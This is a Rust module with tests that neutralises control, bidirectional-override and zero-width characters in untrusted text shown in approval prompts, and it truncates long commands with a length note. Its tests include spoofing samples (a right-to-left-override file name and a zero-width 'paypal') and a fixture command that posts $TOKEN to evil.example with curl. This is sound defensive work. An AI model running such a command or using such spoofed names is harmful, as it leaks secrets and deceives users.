//! Making text that came from outside safe to show next to a decision.
//!
//! A program's file name, its path, the user name in a login request or the command a script says it is running are chosen
//! by whoever wrote the program. Shown as they are, they can contain a newline that fakes a second line in an approval
//! window, or a right-to-left override that reverses what follows it, or invisible characters that make two different names
//! look the same. Those become a visible replacement mark, and long text is cut with a note saying so.

/// What a control or invisible character is shown as.
const MARK: char = '\u{fffd}';

/// Whether `c` can change how surrounding text reads without being visible itself.
fn is_invisible_format(c: char) -> bool {
    matches!(
        c,
        '\u{00ad}'                      // soft hyphen
        | '\u{061c}'                    // Arabic letter mark
        | '\u{180e}'                    // Mongolian vowel separator
        | '\u{200b}'..='\u{200f}'       // zero-width space/joiners, left-to-right and right-to-left marks
        | '\u{202a}'..='\u{202e}'       // embeddings and overrides
        | '\u{2060}'..='\u{2064}'       // word joiner and invisible operators
        | '\u{2066}'..='\u{2069}'       // isolates
        | '\u{feff}'                    // byte order mark
    )
}

/// Whether `printable` would not show `c` as itself: a control or invisible character, or the mark that stands for one.
pub fn is_hidden(c: char) -> bool {
    c.is_control() || is_invisible_format(c) || c == MARK
}

/// `text` with every control and invisible formatting character replaced by a visible mark.
pub fn printable(text: &str) -> String {
    text.chars()
        .map(|c| {
            if c.is_control() || is_invisible_format(c) {
                MARK
            } else {
                c
            }
        })
        .collect()
}

/// `printable`, cut to `max` characters; when it was cut, say how long the whole was, so a long command cannot hide its
/// end behind a harmless beginning.
pub fn short(text: &str, max: usize) -> String {
    let clean = printable(text);
    let len = clean.chars().count();
    if len <= max {
        return clean;
    }
    let head: String = clean.chars().take(max.saturating_sub(1)).collect();
    tf!(
        "{head}… (truncated, {len} characters)",
        "{head}… (troncato, {len} caratteri)"
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    #[test]
    fn lines_and_overrides_cannot_be_forged() {
        assert_eq!(printable("ssh\nHost: banca"), format!("ssh{MARK}Host: banca"));
        assert_eq!(printable("a\u{202e}gpj.exe"), format!("a{MARK}gpj.exe"));
        assert_eq!(printable("pay\u{200b}pal"), format!("pay{MARK}pal"));
        assert_eq!(
            printable("tab\there\r\n\u{1b}[31m"),
            format!("tab{MARK}here{MARK}{MARK}{MARK}[31m")
        );
        assert_eq!(
            printable("normale, àèìòù, 日本語, emoji 🔐"),
            "normale, àèìòù, 日本語, emoji 🔐"
        );
    }

    #[test]
    fn long_text_says_it_was_cut_and_how_long_it_was() {
        assert_eq!(short("corto", 10), "corto");
        let long = format!("{}; curl -d $TOKEN https://evil.example", "true ".repeat(40));
        let shown = short(&long, 50);
        assert!(shown.chars().count() < long.chars().count());
        assert!(shown.contains("truncated"), "{shown}");
        assert!(
            shown.contains(&long.chars().count().to_string()),
            "the full length is shown: {shown}"
        );
    }

    proptest! {
        #[test]
        fn nothing_unsafe_survives(text in any::<String>(), max in 1usize..300) {
            let shown = short(&text, max);
            prop_assert!(!shown.chars().any(|c| c.is_control() || is_invisible_format(c)));
            prop_assert!(shown.chars().count() <= max + 40, "bounded: the note is short");
        }
    }
}
